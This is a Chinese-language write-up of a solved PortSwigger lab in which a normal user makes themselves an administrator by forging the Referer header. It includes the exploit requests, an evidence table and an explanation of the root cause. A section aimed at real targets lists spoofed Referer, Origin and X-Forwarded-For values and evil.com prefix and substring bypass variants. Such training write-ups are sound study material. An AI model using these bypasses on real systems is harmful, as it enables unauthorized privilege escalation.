# Mystery Lab 07：Referer 头做鉴权（Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger Web Security Academy · Access control |
| 实例 | `0a700071049db9f780005da800f50009.web-security-academy.net` |
| 目标 | 普通用户把自己提成管理员 |
| 结果 | **Solved**（面板 `wiener (ADMIN)`，`Congratulations`） |
| 手法 | `Referer: https://<LAB>/admin` 骗过管理动作的鉴权 |

## 一、利用链（3 个请求）

```
登录 wiener:peter

GET  /admin                                                      → 401
POST /admin-roles   username=wiener&action=upgrade               → 401 "Unauthorized"
POST /admin-roles   username=wiener&action=upgrade
     Referer: https://<LAB>/admin                                → 302 /admin

GET  /admin → 200，面板：carlos (NORMAL) / administrator (ADMIN) / wiener (ADMIN)
首页 → Solved
```

同一路径、同一参数、同一会话，只有 `Referer` 不同：没有 → 401，带上后台地址 → 302。

## 二、判据矩阵

| 请求 | Referer | 结果 |
|---|---|---|
| `GET /admin` | 无 | 401 |
| `POST /admin-roles` | 无 | 401 `Unauthorized` |
| `POST /admin-roles` | `https://<LAB>/admin` | **302 `/admin`** |
| `GET /admin`（提权后） | 无 | **200**，`wiener (ADMIN)` |

## 三、为什么成立

| 环节 | 机制 |
|---|---|
| 鉴权依据 | 应用把 `Referer` 是否指向 `/admin` 当作"该操作来自后台页面"的凭据 |
| 可控性 | `Referer` 是**客户端自己写的请求头**，curl / Burp / 脚本随意伪造 |
| 结果 | 任何登录用户都能构造"看起来来自后台"的请求，鉴权退化为装饰 |

顺带说明：`Referer` 在 CSRF 防护里也只是弱信号（浏览器可被 `Referrer-Policy: no-referrer` 抹掉，攻击者用 `https://evil.com/?<目标后台URL>` 也能骗过子串匹配），拿它做**授权**判定属于设计错误。

## 四、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | 普通用户被拒 | `GET /admin` → 401 |
| E2 | 无 Referer 的动作被拒 | `POST /admin-roles` → 401 `Unauthorized` |
| E3 | 伪造 Referer 通过 | 同请求 + `Referer: https://<LAB>/admin` → 302 `/admin` |
| E4 | 提权生效 | `/admin` 200，面板 `wiener (ADMIN)`；首页 `Solved` |

证据文件：`runs/_data/m7_referer.py`、`m7_admin.html`、`m7_home.html`。

## 五、可迁移到真实目标

```
① 抓所有管理动作（改权限、删用户、改配置），逐个去掉 Cookie 里的角色看返回
② 遇到 401/403，不要只换 Cookie/换账号，先试「补一个看起来合理的来源头」：
   Referer: https://TARGET/admin
   Origin:  https://TARGET
   X-Requested-With: XMLHttpRequest
   X-Forwarded-Host / X-Forwarded-For: 127.0.0.1
③ 变体逐一试（判断它到底怎么比对的）：
   完全匹配失败 → 试子串：https://evil.com/?https://TARGET/admin
   试前缀：https://TARGET/admin.evil.com
   试路径：https://TARGET/admin/
   试空值/删头：有的实现「缺头即放行」
④ 判定：状态码从 401/403 变 2xx/3xx，且副作用真实发生（用户列表出现 ADMIN）
```

真实环境里这类实现常见于老后台、内部工具、以及"前端页面 A 调后端接口 B、用 Referer 判断请求来源"的代码。

## 六、教训

1. **401 之后先想"它在看什么"，再想"我在带什么"**。这个 lab 不需要换账号、不需要绕 WAF，只是补了一个头。
2. **来源类头要成套试**：`Referer` / `Origin` / `X-Requested-With` / `X-Forwarded-*`，一次全带上再逐个删，比一个个加更快定位是哪一个在起作用。
3. **判定看副作用**：`/admin` 200 且面板出现 `wiener (ADMIN)` 才算数，302 只是线索。
4. **这类洞的根因是"把客户端可控数据当授权依据"**，与 URL 头覆盖（P4）、方法级鉴权（P5）、多步流程（P6）同属一类：鉴权判定的输入不是服务端可信状态。
